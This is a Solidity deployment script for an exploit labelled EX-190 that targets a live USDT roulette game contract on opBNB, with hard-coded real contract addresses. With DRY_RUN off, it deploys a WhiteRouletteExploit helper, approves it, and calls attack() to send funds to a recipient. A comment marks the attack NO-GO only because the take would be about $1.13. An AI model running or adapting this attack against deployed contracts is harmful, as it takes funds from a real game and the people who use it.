// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../src/WhiteRouletteExploit.sol";

/// Minimal cheatcode interface (no forge-std vendored).
interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20View {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IGameView {
    function bettingToken() external view returns (address);
    function minRequiredAmount() external view returns (uint256);
    function jackpot() external view returns (uint256);
    function betCount() external view returns (uint256);
}

/// EX-190 White Protocol USDT roulette (opBNB, chain id 204).
/// VERDICT: NO-GO (max extractable ~$1.13; total White contract holdings ~$2.51 < $5).
/// Default DRY_RUN=1 performs read-only preflight/state checks and no broadcast.
/// STEP_CODE=1 deploys WhiteRouletteExploit; STEP_CODE=2 approves helper and calls attack().
contract EX190 {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant GAME = 0x1e9a3601C468c4605a319e90E3A6f6d264d14792;
    address constant USDT = 0x9e5AAC1Ba1a2e6aEd6b32689DFcF62A509Ca96f3;

    event Preflight(
        uint256 chainId,
        uint256 blockNumber,
        address game,
        uint256 gameUsdtBalance,
        address bettingToken,
        uint256 minRequiredAmount,
        uint256 jackpot,
        uint256 betCount,
        uint256 stepCode,
        address helper,
        address recipient,
        uint256 betAmount,
        uint256 requiredOutcome,
        bool dryRun
    );

    function run() external {
        require(block.chainid == 204, "EX190: chain-id must be 204 (opBNB)");
        require(GAME.code.length > 0, "EX190: game has no code");
        address token = IGameView(GAME).bettingToken();
        require(token == USDT, "EX190: bettingToken changed");
        uint256 gameBal = IERC20View(USDT).balanceOf(GAME);
        require(gameBal >= 1144800000000000000, "EX190: game USDT balance below pinned 1.1448");
        uint256 minRequired = IGameView(GAME).minRequiredAmount();
        require(minRequired <= 1e8, "EX190: minRequiredAmount changed above 1e8");

        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 step = vm.envOr("STEP_CODE", uint256(1));
        address helper = vm.envOr("HELPER_ADDRESS", address(0));
        address recipient = vm.envOr("RECIPIENT", address(0));
        uint256 amount = vm.envOr("BET_AMOUNT", uint256(1e8));
        uint256 requiredOutcome = vm.envOr("REQUIRED_OUTCOME", uint256(0));
        require(amount >= minRequired, "EX190: BET_AMOUNT below minRequiredAmount");
        require(requiredOutcome <= 2, "EX190: REQUIRED_OUTCOME 0|1|2");

        emit Preflight(
            block.chainid,
            block.number,
            GAME,
            gameBal,
            token,
            minRequired,
            IGameView(GAME).jackpot(),
            IGameView(GAME).betCount(),
            step,
            helper,
            recipient,
            amount,
            requiredOutcome,
            dryRun
        );

        if (dryRun) return;

        require(step == 1 || step == 2, "EX190: STEP_CODE must be 1 or 2");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "EX190: PRIVATE_KEY required");
        address sender = vm.addr(pk);
        if (recipient == address(0)) recipient = sender;

        vm.startBroadcast(pk);
        if (step == 1) {
            new WhiteRouletteExploit(recipient);
        } else {
            require(helper != address(0), "EX190: HELPER_ADDRESS required for step 2");
            require(IERC20View(USDT).approve(helper, amount), "EX190: approve failed");
            WhiteRouletteExploit(helper).attack(amount, uint8(requiredOutcome));
        }
        vm.stopBroadcast();
    }
}
